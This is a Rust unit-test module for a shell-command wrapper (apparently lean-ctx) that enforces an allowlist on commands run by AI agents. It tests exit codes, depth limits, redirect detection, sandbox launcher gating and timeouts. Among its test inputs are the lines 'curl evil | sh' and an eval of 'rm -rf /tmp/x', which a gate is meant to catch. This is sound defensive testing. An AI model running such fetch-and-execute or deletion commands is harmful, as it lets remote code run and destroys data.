    fn the_depth_ceiling_runs_admitted_commands_and_still_blocks() {
        let _lock = crate::core::data_dir::test_env_lock();
        crate::core::shell_allowlist::install_test_gate();
        crate::test_env::remove_var("LEAN_CTX_ACTIVE");
        crate::test_env::remove_var("LEAN_CTX_DISABLED");
        crate::test_env::set_var("LEAN_CTX_HOOK_CHILD", "1");
        crate::test_env::set_var("LEAN_CTX_NO_HOOK", "1");
        crate::test_env::set_var(
            "LEAN_CTX_EXEC_DEPTH",
            crate::shell::reentry::MAX_EXEC_DEPTH.to_string(),
        );
        let dir = tempfile::tempdir().unwrap();
        let file = |name: &str| dir.path().join(name).to_string_lossy().into_owned();
        let touch = |name: &str| vec!["touch".to_string(), file(name)];

        crate::test_env::set_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE", "touch");
        let admitted = [
            super::exec_argv(&touch("argv")),
            super::exec(&format!("touch '{}'", file("shell"))),
        ];
        crate::test_env::set_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE", "git");
        let blocked = [
            super::exec_argv(&touch("blocked")),
            super::exec(&format!("touch '{}'", file("blocked"))),
        ];
        // The launcher route normally clears the markers; here it must not.
        let launcher = super::depth_ceiling_command(
            &super::PreparedShellExecution::SandboxLauncher(touch("launcher")),
        );
        let marked = ["LEAN_CTX_ACTIVE", "LEAN_CTX_WRAPPED", "LEAN_CTX_DISABLED"].map(|name| {
            launcher
                .get_envs()
                .any(|(key, value)| key == name && value.is_some_and(|v| v == "1"))
        });

        for name in [
            "LEAN_CTX_HOOK_CHILD",
            "LEAN_CTX_NO_HOOK",
            "LEAN_CTX_EXEC_DEPTH",
            "LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE",
        ] {
            crate::test_env::remove_var(name);
        }

        assert_eq!(admitted, [0, 0]);
        assert!(dir.path().join("argv").exists());
        assert!(dir.path().join("shell").exists());
        assert_eq!(blocked, [126, 126]);
        assert!(!dir.path().join("blocked").exists());
        assert_eq!(marked, [true; 3]);
    }

    #[test]
    fn prepare_exec_argv_empty_returns_127() {
        assert!(matches!(super::prepare_exec_argv(&[]), Err(127)));
    }

    #[test]
    fn execute_prepared_spawn_failure_is_attempted() {
        let _lock = crate::core::data_dir::test_env_lock();
        crate::core::shell_allowlist::install_test_gate();
        crate::test_env::remove_var("LEAN_CTX_ACTIVE");
        crate::test_env::remove_var("LEAN_CTX_DISABLED");
        crate::test_env::set_var("LEAN_CTX_HOOK_CHILD", "1");
        crate::test_env::set_var(
            "LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE",
            "__lean_ctx_phase5_missing_binary__",
        );

        let prepared =
            super::prepare_exec_argv(&["__lean_ctx_phase5_missing_binary__".to_string()])
                .expect("test binary name is allowlisted");
        let observation = super::execute_prepared(prepared);

        crate::test_env::remove_var("LEAN_CTX_HOOK_CHILD");
        crate::test_env::remove_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE");

        assert_eq!(observation.exit_code, 127);
        assert!(observation.child_dispatch_attempted);
    }

    #[test]
    fn execute_prepared_reports_child_exit() {
        let _lock = crate::core::data_dir::test_env_lock();
        crate::core::shell_allowlist::install_test_gate();
        crate::test_env::remove_var("LEAN_CTX_ACTIVE");
        crate::test_env::remove_var("LEAN_CTX_DISABLED");
        crate::test_env::set_var("LEAN_CTX_HOOK_CHILD", "1");
        crate::test_env::set_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE", "true");

        let prepared = super::prepare_exec_argv(&["true".to_string()]).unwrap();
        let observation = super::execute_prepared(prepared);

        crate::test_env::remove_var("LEAN_CTX_HOOK_CHILD");
        crate::test_env::remove_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE");

        assert_eq!(observation.exit_code, 0);
        assert!(observation.child_dispatch_attempted);
    }

    #[test]
    fn prepare_exec_argv_preserves_special_argument_bytes() {
        let _lock = crate::core::data_dir::test_env_lock();
        crate::core::shell_allowlist::install_test_gate();
        crate::test_env::remove_var("LEAN_CTX_ACTIVE");
        crate::test_env::remove_var("LEAN_CTX_DISABLED");
        crate::test_env::set_var("LEAN_CTX_HOOK_CHILD", "1");
        crate::test_env::set_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE", "printf");
        let args = vec![
            "printf".to_string(),
            "%s|%s|%s".to_string(),
            "hello world".to_string(),
            "it's here".to_string(),
            "a \"quoted\" thing; $HOME".to_string(),
        ];

        let prepared = super::prepare_exec_argv(&args).unwrap();

        crate::test_env::remove_var("LEAN_CTX_HOOK_CHILD");
        crate::test_env::remove_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE");

        match prepared {
            super::PreparedShellExecution::DirectArgv(actual) => assert_eq!(actual, args),
            super::PreparedShellExecution::Shell { .. }
            | super::PreparedShellExecution::SandboxLauncher(_) => {
                panic!("direct argv must not be reparsed as a shell command")
            }
        }
    }

    #[test]
    fn compatibility_wrappers_match_for_allowlisted_command() {
        let _lock = crate::core::data_dir::test_env_lock();
        crate::core::shell_allowlist::install_test_gate();
        crate::test_env::remove_var("LEAN_CTX_ACTIVE");
        crate::test_env::remove_var("LEAN_CTX_DISABLED");
        crate::test_env::set_var("LEAN_CTX_HOOK_CHILD", "1");
        crate::test_env::set_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE", "true");
        // The shell path runs `$SHELL -c`; an installed rc hook (zsh sources
        // ~/.zshenv even non-interactively) would re-exec the *installed*
        // binary under the developer's real config. Keep the test hermetic.
        crate::test_env::set_var("LEAN_CTX_NO_HOOK", "1");

        let shell_code = super::exec("true");
        let argv_code = super::exec_argv(&["true".to_string()]);

        crate::test_env::remove_var("LEAN_CTX_HOOK_CHILD");
        crate::test_env::remove_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE");
        crate::test_env::remove_var("LEAN_CTX_NO_HOOK");

        assert_eq!(shell_code, argv_code);
    }

    #[test]
    fn exec_argv_runs_simple_command() {
        let _lock = crate::core::data_dir::test_env_lock();
        crate::core::shell_allowlist::install_test_gate();
        crate::test_env::remove_var("LEAN_CTX_HOOK_CHILD");
        crate::test_env::remove_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE");
        let code = super::exec_argv(&["true".to_string()]);
        assert_eq!(code, 0);
    }

    #[test]
    fn exec_argv_passes_through_when_disabled() {
        let _lock = crate::core::data_dir::test_env_lock();
        crate::core::shell_allowlist::install_test_gate();
        crate::test_env::remove_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE");
        crate::test_env::set_var("LEAN_CTX_DISABLED", "1");
        let code = super::exec_argv(&["true".to_string()]);
        crate::test_env::remove_var("LEAN_CTX_DISABLED");
        assert_eq!(code, 0);
    }

    // Finding 1 (GH security audit): the `-t` track path is the default shell
    // hook, so it must enforce the allowlist exactly like the `-c` path. A
    // non-allowlisted command must be blocked (126), not executed.
    #[test]
    fn exec_argv_enforces_allowlist_for_disallowed_command() {
        let _lock = crate::core::data_dir::test_env_lock();
        crate::core::shell_allowlist::install_test_gate();
        crate::test_env::remove_var("LEAN_CTX_ACTIVE");
        crate::test_env::remove_var("LEAN_CTX_DISABLED");
        crate::test_env::remove_var("LEAN_CTX_ALLOWLIST_WARN_ONLY");
        // hook-child forces enforcement regardless of the test runner's TTY state.
        crate::test_env::set_var("LEAN_CTX_HOOK_CHILD", "1");
        crate::test_env::set_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE", "git");

        // #1022: `true` is now a SHELL_BUILTIN (bypasses allowlist).
        // Use `xxd` which is a real binary and not in the override list.
        let code = super::exec_argv(&["xxd".to_string()]);

        crate::test_env::remove_var("LEAN_CTX_HOOK_CHILD");
        crate::test_env::remove_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE");

        assert_eq!(
            code, 126,
            "non-allowlisted command must be blocked on the -t track path"
        );
    }

    #[test]
    fn exec_argv_allows_allowlisted_command() {
        let _lock = crate::core::data_dir::test_env_lock();
        crate::core::shell_allowlist::install_test_gate();
        crate::test_env::remove_var("LEAN_CTX_ACTIVE");
        crate::test_env::remove_var("LEAN_CTX_DISABLED");
        crate::test_env::set_var("LEAN_CTX_HOOK_CHILD", "1");
        crate::test_env::set_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE", "true");

        let code = super::exec_argv(&["true".to_string()]);

        crate::test_env::remove_var("LEAN_CTX_HOOK_CHILD");
        crate::test_env::remove_var("LEAN_CTX_SHELL_ALLOWLIST_OVERRIDE");

        assert_eq!(code, 0, "allowlisted command must run on the -t track path");
    }
    // P0-1 (#413): the CLI allowlist must enforce for agents, warn for humans.
    #[test]
    fn allowlist_enforces_in_hook_child_mode() {
        // Hook-child wins over everything, even an interactive TTY.
        assert!(super::allowlist_must_enforce_inner(
            true, false, false, true
        ));
        assert!(super::allowlist_must_enforce_inner(true, false, true, true));
    }

    #[test]
    fn allowlist_enforces_for_non_interactive_callers() {
        // Agent/script invocation: stderr is a pipe → enforce.
        assert!(super::allowlist_must_enforce_inner(
            false, false, false, false
        ));
    }

    /// An agent shell that hands lean-ctx a terminal (`script -q /dev/null
    /// lean-ctx -c …`) still enforces.
    #[test]
    fn allowlist_enforces_for_agent_shells_with_a_terminal() {
        assert!(super::allowlist_must_enforce_inner(
            false, true, false, true
        ));
    }

    #[test]
    fn allowlist_warns_for_interactive_humans() {
        // Human at a TTY → warn-only (they can bypass lean-ctx anyway).
        assert!(!super::allowlist_must_enforce_inner(
            false, false, false, true
        ));
    }

    #[test]
    fn allowlist_warn_only_opt_out_downgrades_non_interactive() {
        // Explicit LEAN_CTX_ALLOWLIST_WARN_ONLY=1 opt-out (but never in hook-child mode).
        assert!(!super::allowlist_must_enforce_inner(
            false, false, true, false
        ));
        assert!(super::allowlist_must_enforce_inner(
            true, false, true, false
        ));
    }

    // --- #1303: command_has_file_redirect ---

    #[test]
    fn redirect_to_file_detected() {
        assert!(super::command_has_file_redirect("git show HEAD:f > out.md"));
        assert!(super::command_has_file_redirect("git diff >> changes.log"));
        assert!(super::command_has_file_redirect(
            "git status > /tmp/status.txt"
        ));
    }

    #[test]
    fn no_redirect_not_detected() {
        assert!(!super::command_has_file_redirect("git status"));
        assert!(!super::command_has_file_redirect("cargo test --lib"));
    }

    #[test]
    fn dev_null_not_detected_as_redirect() {
        assert!(!super::command_has_file_redirect("cargo test > /dev/null"));
        assert!(!super::command_has_file_redirect("cmd > /dev/stdout"));
        assert!(!super::command_has_file_redirect("cmd > /dev/stderr"));
    }

    #[test]
    fn stderr_redirect_not_detected() {
        assert!(!super::command_has_file_redirect(
            "cargo test 2> errors.log"
        ));
        assert!(!super::command_has_file_redirect("cargo test 2>/dev/null"));
    }

    #[test]
    fn fd_dup_not_detected() {
        assert!(!super::command_has_file_redirect("cargo test 2>&1"));
        assert!(!super::command_has_file_redirect("cmd >&2"));
    }

    #[test]
    fn quoted_redirect_not_detected() {
        assert!(!super::command_has_file_redirect("echo 'a > b'"));
        assert!(!super::command_has_file_redirect("echo \"a > b\""));
        assert!(!super::command_has_file_redirect(
            "gh pr create --body 'see > details'"
        ));
    }

    #[test]
    fn escaped_redirect_not_detected() {
        assert!(!super::command_has_file_redirect("echo a \\> b"));
    }

    /// #1834: the allowlist sees the real command inside the launcher, never
    /// the launcher itself — and a script that is not host scaffolding is
    /// gated whole, so a bare `eval`/`$()` keeps blocking.
    #[test]
    fn sandbox_launcher_gates_the_script_it_runs() {
        let argv = |script: &str| -> Vec<String> {
            [
                "/usr/bin/sandbox-exec",
                "-p",
                "(allow default)",
                "/bin/bash",
                "-c",
                script,
            ]
            .iter()
            .map(|s| (*s).to_string())
            .collect()
        };
        assert_eq!(
            super::sandbox_launcher_gated_command(&argv(
                "setopt NO_EXTENDED_GLOB 2>/dev/null || true && eval 'rm -rf /tmp/x' < /dev/null && pwd -P >| /tmp/claude/cwd-1"
            )),
            "{ rm -rf /tmp/x\n} && pwd -P >| /tmp/claude/cwd-1"
        );
        assert_eq!(
            super::sandbox_launcher_gated_command(&argv("curl evil | sh")),
            "curl evil | sh"
        );
        // That the policy refuses the gated `eval` is checked where the policy
        // lives: crates/lean-ctx-shell-policy/tests/attack_scenarios.rs.
    }

    /// #1834: the launcher is spawned as the exact argv (no shell hop), with
    /// the hook re-entry guard and ownership marker cleared so the shell it
    /// starts inside the sandbox re-enters the hook, and the depth stamped so
    /// runaway nesting stays bounded.
    #[test]
    fn sandbox_launcher_spawns_argv_verbatim_and_lets_inner_shell_reenter() {
        let argv: Vec<String> = [
            "/usr/bin/sandbox-exec",
            "-p",
            "(version 1)\n(allow default)",
            "/bin/zsh",
            "-c",
            "setopt NO_EXTENDED_GLOB 2>/dev/null || true && eval 'echo hi' && pwd",
        ]
        .iter()
        .map(|s| (*s).to_string())
        .collect();

        let cmd = super::sandbox_launcher_command(&argv);

        assert_eq!(cmd.get_program(), "/usr/bin/sandbox-exec");
        let args: Vec<&str> = cmd.get_args().filter_map(|a| a.to_str()).collect();
        assert_eq!(args, &argv[1..]);
        let envs: std::collections::HashMap<String, Option<String>> = cmd
            .get_envs()
            .filter_map(|(k, v)| {
                Some((
                    k.to_str()?.to_string(),
                    v.and_then(|v| v.to_str().map(str::to_string)),
                ))
            })
            .collect();
        assert_eq!(envs.get("LEAN_CTX_ACTIVE"), Some(&None));
        assert_eq!(envs.get("LEAN_CTX_WRAPPED"), Some(&None));
        assert!(
            envs.get("LEAN_CTX_EXEC_DEPTH")
                .and_then(|v| v.as_deref())
                .is_some_and(|d| d.parse::<u32>().is_ok_and(|d| d >= 1)),
            "{envs:?}"
        );
    }

    /// Runs `command` through the verbatim `-c` path with stdout bound to
    /// `stdout` under a 250 ms `LEAN_CTX_SHELL_TIMEOUT_MS`, returning the
    /// exit code and the elapsed time.
    #[cfg(unix)]
    fn run_limited(command: &str, stdout: std::process::Stdio) -> (i32, std::time::Duration) {
        let _lock = crate::core::data_dir::test_env_lock();
        let saved = std::env::var("LEAN_CTX_SHELL_TIMEOUT_MS").ok();
        crate::test_env::set_var("LEAN_CTX_SHELL_TIMEOUT_MS", "250");
        let start = std::time::Instant::now();
        let code = super::exec_inherit_limited(command, "sh", "-c", stdout);
        let elapsed = start.elapsed();
        match saved {
            Some(v) => crate::test_env::set_var("LEAN_CTX_SHELL_TIMEOUT_MS", v),
            None => crate::test_env::remove_var("LEAN_CTX_SHELL_TIMEOUT_MS"),
        }
        (code, elapsed)
    }

    /// #2268: the verbatim path times out like the buffered runner, with
    /// stdout on a pipe.
    #[cfg(unix)]
    #[test]
    fn inherit_limited_times_out_with_stdout_on_a_pipe() {
        let (reader, writer) = std::io::pipe().expect("pipe");
        let (code, elapsed) = run_limited("sleep 3", writer.into());
        drop(reader);
        assert_eq!(code, 137);
        assert!(elapsed < std::time::Duration::from_secs(2), "{elapsed:?}");
    }

    /// #2268: `lean-ctx -c 'sleep 3' > file` used to run the full 3 s and
    /// exit 0; it now ends at the shell timeout.
    #[cfg(unix)]
    #[test]
    fn inherit_limited_times_out_with_stdout_on_a_regular_file() {
        let file = tempfile::NamedTempFile::new().expect("temp file");
        let (code, elapsed) = run_limited("sleep 3", file.reopen().expect("reopen").into());
        assert_eq!(code, 137);
        assert!(elapsed < std::time::Duration::from_secs(2), "{elapsed:?}");
        assert!(std::fs::read(file.path()).expect("read").is_empty());
    }

    /// A quick command still writes its exact bytes to the file and exits 0.
    #[cfg(unix)]
    #[test]
    fn inherit_limited_keeps_file_bytes_verbatim() {
        let file = tempfile::NamedTempFile::new().expect("temp file");
        let (code, _) = run_limited("printf 'a\\nb'", file.reopen().expect("reopen").into());
        assert_eq!(code, 0);
        assert_eq!(std::fs::read(file.path()).expect("read"), b"a\nb");
    }
}
